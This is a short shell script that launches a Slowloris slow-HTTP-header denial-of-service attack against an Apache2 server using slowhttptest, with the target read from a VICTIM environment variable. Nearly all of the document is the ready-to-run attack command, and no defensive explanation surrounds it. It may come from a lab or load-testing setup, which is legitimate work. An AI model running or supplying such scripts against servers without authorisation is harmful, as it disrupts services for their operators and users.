#!/bin/sh
# Slowloris (slow HTTP headers) against apache2 with slowhttptest:
# 400 connections opened at 80/s, a new header line every 10 s, for 60 s.
set -u
T=${VICTIM:?VICTIM not set}
slowhttptest -H -c 400 -r 80 -i 10 -s 8192 -l "${SLOW_SECONDS:-60}" -t GET -u "http://$T/" -x 24 -p 3 || true
